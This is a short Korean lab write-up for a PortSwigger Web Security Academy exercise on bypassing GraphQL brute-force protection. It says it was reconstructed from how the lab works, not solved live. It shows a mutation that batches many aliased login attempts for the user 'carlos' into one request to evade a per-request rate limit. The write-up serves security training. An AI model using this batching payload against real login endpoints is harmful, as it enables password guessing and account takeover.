# GraphQL 무차별 대입 방어 우회하기

- 원문: [Lab](https://portswigger.net/web-security/graphql/lab-graphql-brute-force-protection-bypass)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

GraphQL 무차별 대입 방어를 우회.

## 풀이

alias로 한 요청에 여러 시도를 담는다.

```
mutation { a:login(input:{username:"carlos",password:"000"}){token}
           b:login(input:{username:"carlos",password:"001"}){token} ... }
```

## 포인트

- 레이트리밋이 요청 단위라 alias 배치로 우회.
